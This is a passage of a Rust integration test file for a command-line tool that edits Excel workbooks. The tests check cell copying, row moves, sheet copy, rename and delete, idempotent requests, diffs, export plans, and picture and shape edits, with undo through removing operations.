            .is_some_and(|message| message.contains("--to E6")),
        "{refused}"
    );
    // A cell of a merge is copied with the whole merge, as Excel selects it.
    for formats in [false, true] {
        let mut args = vec![
            "cells",
            "copy",
            "copy.xlsx",
            "--sheet",
            "表",
            "--range",
            "A1",
            "--to",
            "E10",
            "--reason",
            "写す",
            "--dry-run",
        ];
        if formats {
            args.push("--formats-only");
        }
        let merged = cli(&store, &args, true);
        assert_eq!(merged["range_widened"]["given"], "A1", "{merged}");
        assert_eq!(merged["range_widened"]["copied"], "A1:B1", "{merged}");
    }
    let refused = cli(
        &store,
        &[
            "cells",
            "copy",
            "copy.xlsx",
            "--sheet",
            "表",
            "--range",
            "C2",
            "--to",
            "A4",
            "--reason",
            "写す",
        ],
        false,
    );
    assert_eq!(refused["error"]["code"], "not_editable", "{refused}");
    let candidate = export(&store, "copy.xlsx", "copy.xlsx");
    let book = cells(fs::read(&candidate).unwrap(), "表");
    assert_eq!(book["A6"], "見出し");
    assert_eq!(book["A7"], "品目");
    assert_eq!(book["B7"], 10);
    assert_eq!(formula_at(&candidate, "C7").as_deref(), Some("B7*2"));
    let sheet = &Workbook::open(&candidate).unwrap().sheets[0];
    assert!(
        sheet["merges"]
            .as_array()
            .unwrap()
            .iter()
            .any(|merge| merge == "A6:B6"),
        "{sheet}"
    );
    assert!(
        sheet["comments"]
            .as_array()
            .unwrap()
            .iter()
            .any(|note| note["address"] == "A7" && note["text"] == "注記"),
        "{sheet}"
    );
    assert_eq!(drawn(&candidate, "B7"), drawn(&candidate, "B2"));
}

/// A book of five items with their numbers under a header, for moves.
fn items_book() -> Vec<u8> {
    use crate::support::hard_cases::{BODY, HEAD, Sheet, workbook};
    let mut sheet = Sheet::default();
    sheet.put("A1", "品目", HEAD);
    sheet.put("B1", "数量", HEAD);
    for (row, name) in ["a", "b", "c", "d", "e"].iter().enumerate() {
        let row = row + 2;
        sheet.put(&format!("A{row}"), name, BODY);
        sheet.put(&format!("B{row}"), &(row - 1).to_string(), BODY);
    }
    workbook(vec![("表".into(), sheet)])
}

/// `documents rows move` moves rows as Excel moves cut rows: their values,
/// formats and formulas, the formulas reading them, there or elsewhere,
/// pointing at them where they go and a sum over the rows keeping its ends;
/// the operations taken back the last first leave the rows and formulas as
/// they were.
#[test]
fn moved_rows_take_their_values_and_formulas() {
    let (_temp, store) = project_bytes("items.xlsx", &items_book(), true);
    values(
        &store,
        "items.xlsx",
        false,
        json!([
            {"sheet":"表","cell":"C3","before":null,"after":"=B3*2","formula":true},
            {"sheet":"表","cell":"C8","before":null,"after":"=SUM(B2:B6)","formula":true},
            {"sheet":"表","cell":"D2","before":null,"after":"=B4","formula":true}
        ]),
        true,
    );
    cli(
        &store,
        &[
            "format",
            "items.xlsx",
            "--sheet",
            "表",
            "--range",
            "A3",
            "--bold",
            "true",
            "--id",
            "bold",
            "--reason",
            "強調",
        ],
        true,
    );
    let moved = cli(
        &store,
        &[
            "rows",
            "move",
            "items.xlsx",
            "--sheet",
            "表",
            "--from",
            "3",
            "--after",
            "5",
            "--id",
            "mv",
            "--reason",
            "並べ替え",
        ],
        true,
    );
    assert_eq!(moved["state"], "written", "{moved}");
    assert_eq!(
        moved["operations"],
        json!(["mv-insert", "mv-copy", "mv-delete", "mv-bold-1"]),
        "{moved}"
    );
    // A formula elsewhere reading a row moved follows it. The row that was
    // row 4 is shown at row 3 now, the row above it moved away.
    let second = cli(
        &store,
        &[
            "rows",
            "move",
            "items.xlsx",
            "--sheet",
            "表",
            "--from",
            "3",
            "--before",
            "2",
            "--id",
            "m2",
            "--reason",
            "並べ替え",
        ],
        true,
    );
    assert_eq!(second["formulas"], 1, "{second}");
    let candidate = export(&store, "items.xlsx", "items.xlsx");
    let book = cells(fs::read(&candidate).unwrap(), "表");
    let names: Vec<&Value> = (2..=6).map(|row| &book[&format!("A{row}")]).collect();
    assert_eq!(names, ["c", "a", "d", "b", "e"]);
    assert_eq!(book["B5"], 2);
    assert_eq!(formula_at(&candidate, "C5").as_deref(), Some("B5*2"));
    assert_eq!(formula_at(&candidate, "C3"), None);
    // Rows put before a sum's first row are left out of it, as Excel does.
    assert_eq!(formula_at(&candidate, "C8").as_deref(), Some("SUM(B3:B6)"));
    assert_eq!(formula_at(&candidate, "D3").as_deref(), Some("B2"));
    let workbook = Workbook::open(&candidate).unwrap();
    let format = |address: &str| {
        workbook.cells[0]
            .iter()
            .find(|cell| &*cell.address == address)
            .map(|cell| cell.format)
    };
    // The bold the row moved was given goes with it.
    assert_ne!(format("A5"), format("A4"));
    // Taken back the last first, the rows and formulas are as they were.
    let listed = cli(&store, &["operations", "list", "items.xlsx"], true);
    let ids: Vec<String> = listed["items"]
        .as_array()
        .unwrap()
        .iter()
        .map(|o| o["id"].as_str().unwrap().to_owned())
        .collect();
    for operation in ids.iter().rev().filter(|id| *id != "bold") {
        cli(
            &store,
            &["operations", "remove", "items.xlsx", "--id", operation],
            true,
        );
    }
    let candidate = export(&store, "items.xlsx", "items-back.xlsx");
    let book = cells(fs::read(&candidate).unwrap(), "表");
    let names: Vec<&Value> = (2..=6).map(|row| &book[&format!("A{row}")]).collect();
    assert_eq!(names, ["a", "b", "c", "d", "e"]);
    assert_eq!(formula_at(&candidate, "C3").as_deref(), Some("B3*2"));
    assert_eq!(formula_at(&candidate, "D2").as_deref(), Some("B4"));
}

/// A formula copied after rows are inserted above it is written as the
/// cells stand after them, so its references are not moved again.
#[test]
fn formulas_copied_after_insertions_read_the_cells_they_are_pasted_by() {
    let (_temp, store) = project_bytes("items.xlsx", &items_book(), true);
    values(
        &store,
        "items.xlsx",
        false,
        json!([{"sheet":"表","cell":"C2","before":null,"after":"=B2*2","formula":true}]),
        true,
    );
    cli(
        &store,
        &[
            "rows",
            "insert",
            "items.xlsx",
            "--sheet",
            "表",
            "--after",
            "1",
            "--id",
            "r1",
            "--reason",
            "空ける",
        ],
        true,
    );
    cli(
        &store,
        &[
            "cells",
            "copy",
            "items.xlsx",
            "--sheet",
            "表",
            "--range",
            "C3",
            "--to",
            "C6",
            "--reason",
            "写す",
        ],
        true,
    );
    let candidate = export(&store, "items.xlsx", "items.xlsx");
    assert_eq!(formula_at(&candidate, "C3").as_deref(), Some("B3*2"));
    assert_eq!(formula_at(&candidate, "C6").as_deref(), Some("B6*2"));
}

/// The names of the sheets of the workbook at `path`, in order.
fn sheet_names(path: &Path) -> Vec<String> {
    Workbook::open(path)
        .unwrap()
        .sheets
        .iter()
        .map(|sheet| sheet["name"].as_str().unwrap().to_owned())
        .collect()
}

/// `documents sheets copy` copies a worksheet as Excel's Move or Copy does,
/// with the current values of its page and its formulas naming the copy
/// where they name the sheet, and `sheets add` adds an empty one; the
/// sheets take values and row operations like the others, and are taken
/// back after the operations on them.
#[test]
fn sheets_are_added_and_copied_with_their_values() {
    let (_temp, store) = project_bytes("items.xlsx", &items_book(), true);
    values(
        &store,
        "items.xlsx",
        false,
        json!([
            {"sheet":"表","cell":"B2","before":1,"after":9},
            {"sheet":"表","cell":"C2","before":null,"after":"=表!B2*2","formula":true}
        ]),
        true,
    );
    cli(
        &store,
        &[
            "format",
            "items.xlsx",
            "--sheet",
            "表",
            "--range",
            "A2",
            "--bold",
            "true",
            "--id",
            "bold",
            "--reason",
            "強調",
        ],
        true,
    );
    let copied = cli(
        &store,
        &[
            "sheets",
            "copy",
            "items.xlsx",
            "--sheet",
            "表",
            "--name",
            "写し",
            "--id",
            "cp",
            "--reason",
            "写す",
        ],
        true,
    );
    assert_eq!(copied["state"], "written", "{copied}");
    assert_eq!(copied["sheets"], json!(["表", "写し"]), "{copied}");
    // The format recorded on the sheet is recorded on the copy too.
    assert_eq!(copied["copied_operations"], json!(["cp-bold"]), "{copied}");
    cli(
        &store,
        &[
            "sheets",
            "add",
            "items.xlsx",
            "--name",
            "空",
            "--before",
            "写し",
            "--id",
            "ad",
            "--reason",
            "足す",
        ],
        true,
    );
    let refused = cli(
        &store,
        &[
            "sheets",
            "add",
            "items.xlsx",
            "--name",
            "表",
            "--reason",
            "足す",
        ],
        false,
    );
    assert_eq!(refused["error"]["code"], "invalid_sheet", "{refused}");
    values(
        &store,
        "items.xlsx",
        false,
        json!([{"sheet":"写し","cell":"A3","before":"b","after":"x"}]),
        true,
    );
    cli(
        &store,
        &[
            "rows",
            "insert",
            "items.xlsx",
            "--sheet",
            "写し",
            "--after",
            "2",
            "--id",
            "r1",
            "--reason",
            "空ける",
        ],
        true,
    );
    let candidate = export(&store, "items.xlsx", "items.xlsx");
    assert_eq!(sheet_names(&candidate), ["表", "空", "写し"]);
    let copy = cells(fs::read(&candidate).unwrap(), "写し");
    assert_eq!(copy["B2"], 9);
    assert_eq!(copy["A4"], "x");
    assert_eq!(copy["A5"], "c");
    let book = Workbook::open(&candidate).unwrap();
    let formula = |sheet: usize, address: &str| {
        book.cells[sheet]
            .iter()
            .find(|cell| &*cell.address == address)
            .and_then(|cell| cell.formula.as_deref().map(str::to_owned))
    };
    assert_eq!(formula(0, "C2").as_deref(), Some("表!B2*2"));
    assert_eq!(formula(2, "C2").as_deref(), Some("写し!B2*2"));
    assert!(cells(fs::read(&candidate).unwrap(), "空").is_empty());
    let format = |sheet: usize, address: &str| {
        book.cells[sheet]
            .iter()
            .find(|cell| &*cell.address == address)
            .map(|cell| cell.format)
    };
    assert_eq!(format(2, "A2"), format(0, "A2"));
    assert_ne!(format(2, "A2"), format(2, "A3"));
    let kept = cli(
        &store,
        &["operations", "remove", "items.xlsx", "--id", "cp"],
        false,
    );
    assert_eq!(kept["error"]["code"], "operation_has_dependents", "{kept}");
    for operation in ["r1", "ad", "cp-bold", "cp"] {
        cli(
            &store,
            &["operations", "remove", "items.xlsx", "--id", operation],
            true,
        );
    }
    assert!(
        !files(&store, "items.xlsx")
            .keys()
            .any(|name| name.contains("写し"))
    );
    let candidate = export(&store, "items.xlsx", "items-back.xlsx");
    assert_eq!(sheet_names(&candidate), ["表"]);
}

/// `documents sheets rename` and `sheets delete` change sheets of the
/// original after every other edit, as Excel does: formulas naming a sheet
/// renamed name it so, a sheet deleted goes with what is recorded on it and
/// formulas naming it read #REF!, and the last visible sheet stays. Taken
/// back, a sheet deleted comes back as the original holds it.
#[test]
fn sheets_are_renamed_and_deleted_after_the_other_edits() {
    use crate::support::hard_cases::{BODY, Sheet, workbook};
    let mut first = Sheet::default();
    first.put("A1", "品目", BODY);
    first.put("B1", "2", BODY);
    let mut second = Sheet::default();
    second.put("A1", "別表", BODY);
    let (_temp, store) = project_bytes(
        "two.xlsx",
        &workbook(vec![("表".into(), first), ("別".into(), second)]),
        true,
    );
    values(
        &store,
        "two.xlsx",
        false,
        json!([
            {"sheet":"表","cell":"C1","before":null,"after":"=表!B1+別!A2","formula":true},
            {"sheet":"別","cell":"A1","before":"別表","after":"変更"}
        ]),
        true,
    );
    let renamed = cli(
        &store,
        &[
            "sheets",
            "rename",
            "two.xlsx",
            "--sheet",
            "表",
            "--name",
            "品目表",
            "--id",
            "rn",
            "--reason",
            "名前",
        ],
        true,
    );
    assert_eq!(renamed["sheets"], json!(["品目表", "別"]), "{renamed}");
    cli(
        &store,
        &[
            "notes", "set", "two.xlsx", "--sheet", "別", "--cell", "A1", "--text", "注", "--id",
            "nt", "--reason", "注記",
        ],
        true,
    );
    let deleted = cli(
        &store,
        &[
            "sheets", "delete", "two.xlsx", "--sheet", "別", "--id", "dl", "--reason", "不要",
        ],
        true,
    );
    assert_eq!(deleted["dropped_operations"], json!(["nt"]), "{deleted}");
    assert_eq!(deleted["sheets"], json!(["品目表"]), "{deleted}");
    let last = cli(
        &store,
        &[
            "sheets", "delete", "two.xlsx", "--sheet", "表", "--reason", "不要",
        ],
        false,
    );
    assert_eq!(last["error"]["code"], "invalid_sheet", "{last}");
    let candidate = export(&store, "two.xlsx", "two.xlsx");
    assert_eq!(sheet_names(&candidate), ["品目表"]);
    assert_eq!(
        formula_at(&candidate, "C1").as_deref(),
        Some("品目表!B1+#REF!")
    );
    cli(
        &store,
        &["operations", "remove", "two.xlsx", "--id", "dl"],
        true,
    );
    let candidate = export(&store, "two.xlsx", "two-back.xlsx");
    assert_eq!(sheet_names(&candidate), ["品目表", "別"]);
    assert_eq!(cells(fs::read(&candidate).unwrap(), "別")["A1"], "別表");
    assert_eq!(
        formula_at(&candidate, "C1").as_deref(),
        Some("品目表!B1+別!A2")
    );
}

/// Values edited in a workbook whose operations copy and add sheets are
/// placed on the layout of the sheets the operations leave, with the fonts
/// of the copy, as an edit loading the layout whole places them.
#[test]
fn values_edited_beside_added_sheets_keep_the_fonts_of_the_copy() {
    let (_temp, store) = project_bytes("items.xlsx", &items_book(), true);
    cli(
        &store,
        &[
            "sheets",
            "copy",
            "items.xlsx",
            "--sheet",
            "表",
            "--name",
            "写し",
            "--id",
            "cp",
            "--reason",
            "写す",
        ],
        true,
    );
    cli(
        &store,
        &[
            "sheets",
            "add",
            "items.xlsx",
            "--name",
            "空",
            "--before",
            "写し",
            "--id",
            "ad",
            "--reason",
            "足す",
        ],
        true,
    );
    values(
        &store,
        "items.xlsx",
        false,
        json!([{"sheet":"写し","cell":"A3","before":"b","after":"x"}]),
        true,
    );
    let layout =
        fs::read_to_string(store.document("items.xlsx").unwrap().join("layout.yml")).unwrap();
    assert!(!layout.contains("font: null"), "{layout}");
}

#[test]
fn a_written_request_sent_again_is_unchanged_and_plans_and_diffs_tell_each_change_once() {
    let (_temp, store) = project("order.xlsx", true);
    let git = |args: &[&str]| {
        let done = Command::new("git")
            .current_dir(&store.root)
            .env_remove("GIT_DIR")
            .args(["-c", "user.name=test", "-c", "user.email=test@example.com"])
            .args(args)
            .output()
            .unwrap();
        assert!(
            done.status.success(),
            "{}",
            String::from_utf8_lossy(&done.stderr)
        );
    };
    git(&["init", "-q"]);
    git(&["add", "-A"]);
    git(&["commit", "-q", "-m", "base"]);

    let written = values(
        &store,
        "order.xlsx",
        false,
        json!([{"sheet":"受注","cell":"B2","before":2,"after":5}]),
        true,
    );
    assert_eq!(written["state"], "written", "{written}");
    assert!(written["next_actions"].is_array());
    let request = fs::read(store.root.join("edits.json")).unwrap();
    let held = files(&store, "order.xlsx");
    // The request sent again, as after a response that did not arrive, is
    // the last the document records: nothing is written and no step follows.
    let again = cli(
        &store,
        &["values", "order.xlsx", "--input", "edits.json"],
        true,
    );
    assert_eq!(again["state"], "unchanged", "{again}");
    assert_eq!(again["already_recorded"], true);
    assert_eq!(again["edits"], 1);
    assert_eq!(again["check"]["state"], "needs_review");
    assert!(again.get("next_actions").is_none(), "{again}");
    assert_eq!(files(&store, "order.xlsx"), held);

    // A row operation is told once by a diff: the layout's record of it
    // repeats the pending operation.
    cli(
        &store,
        &[
            "rows",
            "insert",
            "order.xlsx",
            "--sheet",
            "受注",
            "--after",
            "last",
            "--reason",
            "追加",
            "--id",
            "added",
        ],
        true,
    );
    let diff = cli(&store, &["diff", "order.xlsx"], true);
    let paths: Vec<&str> = diff["items"]
        .as_array()
        .unwrap()
        .iter()
        .map(|item| item["path"].as_str().unwrap())
        .collect();
    assert!(paths.contains(&"/mappings.yml/operations"), "{diff}");
    assert!(paths.contains(&"/mappings.yml/value_edits"), "{diff}");
    assert!(!paths.contains(&"/layout.yml/history"), "{diff}");
    assert_eq!(diff["summary"]["git_to_current"], paths.len());
    assert_eq!(diff["page"]["total"], paths.len());
    let full = cli(&store, &["diff", "order.xlsx", "--full"], true);
    assert!(
        full["comparisons"][0]["changes"]
            .as_array()
            .unwrap()
            .iter()
            .any(|change| change["path"] == "/layout.yml/history"),
        "{full}"
    );

    // After another edit the earlier request is no longer the last one.
    values(
        &store,
        "order.xlsx",
        false,
        json!([{"sheet":"受注","cell":"B2","before":5,"after":6}]),
        true,
    );
    fs::write(store.root.join("edits.json"), request).unwrap();
    let stale = cli(
        &store,
        &["values", "order.xlsx", "--input", "edits.json"],
        false,
    );
    assert_eq!(stale["error"]["code"], "base_changed", "{stale}");
    // The refusal gives the content and original the document has now, so
    // that the edit is sent again without reading the hashes first.
    let now = &stale["error"]["current"];
    assert_eq!(now["base"].as_str().map(str::len), Some(64), "{stale}");
    assert_eq!(
        now["source_sha256"].as_str().map(str::len),
        Some(64),
        "{stale}"
    );
    assert!(stale["error"].get("next_actions").is_none(), "{stale}");

    // The plan of an export lists what it writes; what the content never
    // writes back is counted by reason.
    cli(
        &store,
        &["review", "order.xlsx", "--reviewer", "test"],
        true,
    );
    let plan = cli(&store, &["export", "order.xlsx"], true);
    let items = plan["items"].as_array().unwrap();
    assert!(!items.is_empty(), "{plan}");
    assert!(
        items.iter().all(|item| item["category"] != "excluded"),
        "{plan}"
    );
    assert_eq!(plan["page"]["total"], items.len());
    for category in ["changes", "operations", "value_edits"] {
        assert!(
            items.iter().any(|item| item["category"] == category),
            "{category}: {plan}"
        );
    }
    let excluded = plan["summary"]["excluded"].as_u64().unwrap();
    let by_reason: u64 = plan["excluded_by_reason"]
        .as_object()
        .map(|reasons| reasons.values().map(|count| count.as_u64().unwrap()).sum())
        .unwrap_or(0);
    assert_eq!(by_reason, excluded, "{plan}");
    let full = cli(&store, &["export", "order.xlsx", "--full"], true);
    assert_eq!(full["excluded"].as_array().unwrap().len() as u64, excluded);
}

/// A workbook whose first sheet shows the pictures `bars.png` over B2:D6
/// and `checklist.png` over F2:H6, as an export of `documents images add`
/// writes them; with the IDs of the two.
fn picture_book() -> (Vec<u8>, [String; 2]) {
    let (_temp, store) = project_bytes("layout.xlsx", &layout_book(), true);
    let assets = store.document("layout.xlsx").unwrap().join("assets");
    fs::create_dir_all(&assets).unwrap();
    let pictures = Path::new(env!("CARGO_MANIFEST_DIR")).join("tests/support/pictures");
    for (name, from, to) in [("bars", "B2", "D6"), ("checklist", "F2", "H6")] {
        fs::copy(
            pictures.join(format!("{name}.png")),
            assets.join(format!("{name}.png")),
        )
        .unwrap();
        cli(
            &store,
            &[
                "images",
                "add",
                "layout.xlsx",
                "--sheet",
                "概要",
                "--from",
                from,
                "--to",
                to,
                "--asset",
                &format!("assets/{name}.png"),
                "--reason",
                "画像を追加",
            ],
            true,
        );
    }
    let bytes = fs::read(export(&store, "layout.xlsx", "pictures.xlsx")).unwrap();
    let book = Workbook::from_bytes(bytes.clone()).unwrap();
    let ids: Vec<String> = book.sheets[0]["drawings"]
        .as_array()
        .unwrap()
        .iter()
        .map(|drawing| drawing["id"].as_str().unwrap().to_owned())
        .collect();
    (bytes, [ids[0].clone(), ids[1].clone()])
}

/// `documents images replace` shows another image in a picture of the
/// original, in its place and size, and `documents drawings delete` takes a
/// picture away: the content names the new image and no longer the picture
/// taken away, the export holds neither image replaced, and an operation
/// taken back brings the picture back.
#[test]
fn pictures_are_replaced_and_deleted() {
    let (bytes, [first, second]) = picture_book();
    let (_temp, store) = project_bytes("pictures.xlsx", &bytes, true);
    let page = |store: &Store| {
        String::from_utf8(files(store, "pictures.xlsx")["content/概要.yml"].clone()).unwrap()
    };
    let elements = |store: &Store| {
        let out = store.root.join("elements.json");
        cli(
            store,
            &[
                "elements-read",
                "pictures.xlsx",
                "--out",
                out.to_str().unwrap(),
            ],
            true,
        );
        let text = fs::read_to_string(&out).unwrap();
        fs::remove_file(out).unwrap();
        text
    };
    assert!(
        elements(&store).contains("assets/image-001.png"),
        "{}",
        elements(&store)
    );
    let assets = store.document("pictures.xlsx").unwrap().join("assets");
    fs::copy(
        Path::new(env!("CARGO_MANIFEST_DIR")).join("tests/support/pictures/flow.png"),
        assets.join("flow.png"),
    )
    .unwrap();
    let picture = |command: &[&str], drawing: &str, more: &[&str], expected: bool| {
        let mut args = command.to_vec();
        args.extend([
            "pictures.xlsx",
            "--sheet",
            "概要",
            "--drawing",
            drawing,
            "--reason",
            "画像を変更",
        ]);
        args.extend(more);
        cli(&store, &args, expected)
    };
    // A dry run writes nothing.
    let planned = picture(
        &["images", "replace"],
        &first,
        &["--asset", "assets/flow.png", "--dry-run"],
        true,
    );
    assert_eq!(planned["state"], "planned", "{planned}");
    assert!(elements(&store).contains("assets/image-001.png"));
    let replaced = picture(
        &["images", "replace"],
        &first,
        &["--asset", "assets/flow.png", "--id", "swap"],
        true,
    );
    assert_eq!(replaced["state"], "written", "{replaced}");
    assert_eq!(
        replaced["replaced"]["asset"], "assets/image-001.png",
        "{replaced}"
    );
    assert_eq!(replaced["image"]["asset"], "assets/flow.png", "{replaced}");
    assert!(replaced["image"]["size"].is_array(), "{replaced}");
    assert_eq!(replaced["stretched"], true, "{replaced}");
    // The page names the new image, without what was read of the old one.
    assert!(
        page(&store).contains("asset: assets/flow.png") && !page(&store).contains("月別売上"),
        "{}",
        page(&store)
    );
    let shown = elements(&store);
    assert!(
        shown.contains("assets/flow.png") && !shown.contains("assets/image-001.png"),
        "{shown}"
    );
    // The same command again records nothing more.
    let again = picture(
        &["images", "replace"],
        &first,
        &["--asset", "assets/flow.png", "--id", "swap"],
        true,
    );
    assert_eq!(again["state"], "unchanged", "{again}");
    let refused = picture(
        &["images", "replace"],
        &first,
        &["--asset", "assets/missing.png"],
        false,
    );
    assert_eq!(refused["error"]["code"], "invalid_asset", "{refused}");
    let refused = picture(
        &["images", "replace"],
        "xl/drawings/drawing1.xml#99",
        &["--asset", "assets/flow.png"],
        false,
    );
    assert_eq!(refused["error"]["code"], "target_not_found", "{refused}");
    // An ID none of the sheet's drawings has lists them to choose from.
    let listed: Vec<&str> = refused["error"]["drawings"]
        .as_array()
        .unwrap()
        .iter()
        .map(|d| d["id"].as_str().unwrap())
        .collect();
    assert!(
        listed.contains(&first.as_str()) && listed.contains(&second.as_str()),
        "{refused}"
    );
    // The names other replies give a drawing point to its ID.
    let number = first.rsplit('#').next().unwrap();
    for given in [format!("visual_{first}"), format!("shape-{number}")] {
        let refused = picture(&["drawings", "delete"], &given, &["--dry-run"], false);
        assert_eq!(refused["error"]["code"], "target_not_found", "{refused}");
        assert_eq!(
            refused["error"]["drawing"]["id"],
            first.as_str(),
            "{refused}"
        );
    }
    let deleted = picture(&["drawings", "delete"], &second, &["--id", "drop"], true);
    assert_eq!(deleted["state"], "written", "{deleted}");
    assert!(!elements(&store).contains("assets/image-002.png"));
    assert!(!page(&store).contains("image-002.png"), "{}", page(&store));
    // A picture taken away is not placed, replaced or taken away again.
    for refused in [
        picture(
            &["drawings", "place"],
            &second,
            &["--placement", "absolute"],
            false,
        ),
        picture(
            &["images", "replace"],
            &second,
            &["--asset", "assets/flow.png"],
            false,
        ),
        picture(&["drawings", "delete"], &second, &[], false),
    ] {
        assert_eq!(refused["error"]["code"], "target_not_found", "{refused}");
    }
    let candidate = export(&store, "pictures.xlsx", "replaced.xlsx");
    let drawing_part = first.split('#').next().unwrap();
    let number = |id: &str| format!(r#"cNvPr id="{}""#, id.rsplit('#').next().unwrap());
    let drawing = part_text(&candidate, drawing_part);
    assert!(
        drawing.contains(&number(&first)) && !drawing.contains(&number(&second)),
        "{drawing}"
    );
    let relationships = part_text(&candidate, "xl/drawings/_rels/drawing1.xml.rels");
    assert_eq!(
        relationships.matches("<Relationship ").count(),
        1,
        "{relationships}"
    );
    assert!(relationships.contains("media/flow.png"), "{relationships}");
    let written = Workbook::from_bytes(fs::read(&candidate).unwrap()).unwrap();
    let media: Vec<&String> = written
        .parts
        .keys()
        .filter(|part| part.starts_with("xl/media/"))
        .collect();
    assert_eq!(media, ["xl/media/flow.png"], "{media:?}");
    assert_eq!(
        written.parts["xl/media/flow.png"],
        fs::read(assets.join("flow.png")).unwrap()
    );
    // A copy of the sheet shows its pictures as the operations leave them.
    let copied = cli(
        &store,
        &[
            "sheets",
            "copy",
            "pictures.xlsx",
            "--sheet",
            "概要",
            "--name",
            "写し",
            "--id",
            "copy",
            "--reason",
            "シートを複製",
        ],
        true,
    );
    assert_eq!(copied["state"], "written", "{copied}");
    let copy =
        String::from_utf8(files(&store, "pictures.xlsx")["content/写し.yml"].clone()).unwrap();
    assert_eq!(copy.matches("- image:").count(), 1, "{copy}");
    let candidate = export(&store, "pictures.xlsx", "copied.xlsx");
    let written = Workbook::from_bytes(fs::read(&candidate).unwrap()).unwrap();
    let copied_drawings = written
        .sheets
        .iter()
        .find(|sheet| sheet["name"] == "写し")
        .unwrap()["drawings"]
        .as_array()
        .unwrap()
        .clone();
    assert_eq!(copied_drawings.len(), 1, "{copied_drawings:?}");
    // A picture of the copy is changed like one of the original, and the
    // operations recorded on the copy are taken back before it.
    let kept = format!(
        "xl/drawings/drawing-copy.xml#{}",
        first.rsplit('#').next().unwrap()
    );
    let placed = cli(
        &store,
        &[
            "drawings",
            "delete",
            "pictures.xlsx",
            "--sheet",
            "写し",
            "--drawing",
            &kept,
            "--id",
            "copy-clear",
            "--reason",
            "写しの画像を削除",
        ],
        true,
    );
    assert_eq!(placed["state"], "written", "{placed}");
    for id in ["copy-clear", "copy-drop", "copy-swap", "copy"] {
        cli(
            &store,
            &["operations", "remove", "pictures.xlsx", "--id", id],
            true,
        );
    }
    // The picture comes back with the operation taken back.
    cli(
        &store,
        &["operations", "remove", "pictures.xlsx", "--id", "drop"],
        true,
    );
    assert!(elements(&store).contains("assets/image-002.png"));
    // A picture that goes with the rows a deletion takes is gone before
    // its image is replaced, and the export writes the rest.
    picture(
        &["drawings", "place"],
        &first,
        &["--placement", "twoCell"],
        true,
    );
    cli(
        &store,
        &[
            "rows",
            "delete",
            "pictures.xlsx",
            "--sheet",
            "概要",
            "--from",
            "2",
            "--count",
            "5",
            "--reason",
            "行を削除",
        ],
        true,
    );
    assert!(!elements(&store).contains("assets/flow.png"));
    let candidate = export(&store, "pictures.xlsx", "taken.xlsx");
    let drawing = part_text(&candidate, drawing_part);
    assert!(
        !drawing.contains(&number(&first)) && drawing.contains(&number(&second)),
        "{drawing}"
    );
}

/// `documents drawings add` adds a text box or shape with its text in the
/// font given over a cell range: rows inserted after it move it with its
/// top left cell, the drawings it lies over are named, and the workbook
/// written reads it back as a shape with that text.
#[test]
fn text_boxes_and_shapes_are_added_with_their_text() {
    let (bytes, [first, _]) = picture_book();
    let (_temp, store) = project_bytes("pictures.xlsx", &bytes, true);
    let add = |args: &[&str], expected: bool| {
        let mut all = vec![
            "drawings",
            "add",
            "pictures.xlsx",
            "--sheet",
            "概要",
            "--reason",
            "注記を追加",
        ];
        all.extend(args);
        cli(&store, &all, expected)
    };
    let added = add(
        &[
            "--from",
            "J2",
            "--to",
            "M5",
            "--text",
            "注意 <A&B>\n確認済み",
            "--font-size",
            "14",
            "--font-color",
            "FF0000",
            "--bold",
            "--id",
            "note",
        ],
        true,
    );
    assert_eq!(added["state"], "written", "{added}");
    assert_eq!(added["overlaps"], json!([]), "{added}");
    // The same command again records nothing more.
    let again = add(
        &[
            "--from",
            "J2",
            "--to",
            "M5",
            "--text",
            "注意 <A&B>\n確認済み",
            "--font-size",
            "14",
            "--font-color",
            "FF0000",
            "--bold",
            "--id",
            "note",
        ],
        true,
    );
    assert_eq!(again["state"], "unchanged", "{again}");
    // A shape over a picture of the original names it.
    let framed = add(
        &[
            "--from",
            "B2",
            "--to",
            "C3",
            "--geometry",
            "roundRect",
            "--fill",
            "FFF2CC",
            "--line",
            "none",
            "--text",
            "枠",
            "--horizontal",
            "center",
            "--vertical",
            "middle",
            "--name",
            "枠 1",
        ],
        true,
    );
    assert_eq!(framed["overlaps"], json!([first]), "{framed}");
    for (args, code) in [
        (vec!["--from", "C3", "--to", "B2"], "invalid_operation"),
        (
            vec!["--from", "B8", "--to", "C9", "--fill", "red"],
            "invalid_operation",
        ),
        (
            vec!["--from", "B8", "--to", "C9", "--name", "枠 1"],
            "writeback_refused",
        ),
    ] {
        let refused = add(&args, false);
        assert_eq!(refused["error"]["code"], code, "{refused}");
    }
    // Rows inserted above move the text box with its top left cell.
    cli(
        &store,
        &[
            "rows",
            "insert",
            "pictures.xlsx",
            "--sheet",
            "概要",
            "--after",
            "1",
            "--count",
            "2",
            "--reason",
            "行を追加",
        ],
        true,
    );
    let candidate = export(&store, "pictures.xlsx", "noted.xlsx");
    let drawing = part_text(&candidate, "xl/drawings/drawing1.xml");
    assert!(
        drawing.contains(
            r#"<xdr:from><xdr:col>9</xdr:col><xdr:colOff>0</xdr:colOff><xdr:row>3</xdr:row>"#
        ) && drawing.contains(r#"<xdr:cNvSpPr txBox="1"/>"#)
            && drawing.contains(r#"sz="1400" b="1""#)
            && drawing.contains("<a:t>注意 &lt;A&amp;B&gt;</a:t>")
            && drawing.contains("<a:t>確認済み</a:t>")
            // The text box has no outline; the shape given none has none.
            && drawing.matches("<a:ln><a:noFill/></a:ln>").count() == 2,
        "{drawing}"
    );
    let written = Workbook::from_bytes(fs::read(&candidate).unwrap()).unwrap();
    let drawings = written.sheets[0]["drawings"].as_array().unwrap();
    let texts: Vec<&str> = drawings
        .iter()
        .filter_map(|drawing| drawing["text"].as_str())
        .filter(|text| !text.is_empty())
        .collect();
    assert_eq!(texts, ["注意 <A&B>\n確認済み", "枠"], "{drawings:?}");
    let named: Vec<&str> = drawings
        .iter()
        .filter_map(|drawing| drawing["name"].as_str())
        .collect();
    assert!(
        named.contains(&"TextBox 1") && named.contains(&"枠 1"),
        "{named:?}"
    );
    // The operations placed after it on the sheet are taken back first.
    let refused = cli(
        &store,
        &["operations", "remove", "pictures.xlsx", "--id", "note"],
        false,
    );
    assert_eq!(
        refused["error"]["code"], "operation_has_dependents",
        "{refused}"
    );
}

/// `documents drawings delete` takes a shape away with its text, a group
/// with the shapes it holds, and a connector; a shape a connector joins is
/// refused until the connector is deleted, and an operation taken back
/// brings the shape back with its text and the edit made to it.
#[test]
fn shapes_are_deleted_with_their_text() {
    let (_temp, store) = project_bytes("drawing.xlsx", &drawing_sheet(), true);
    let page = |store: &Store| {
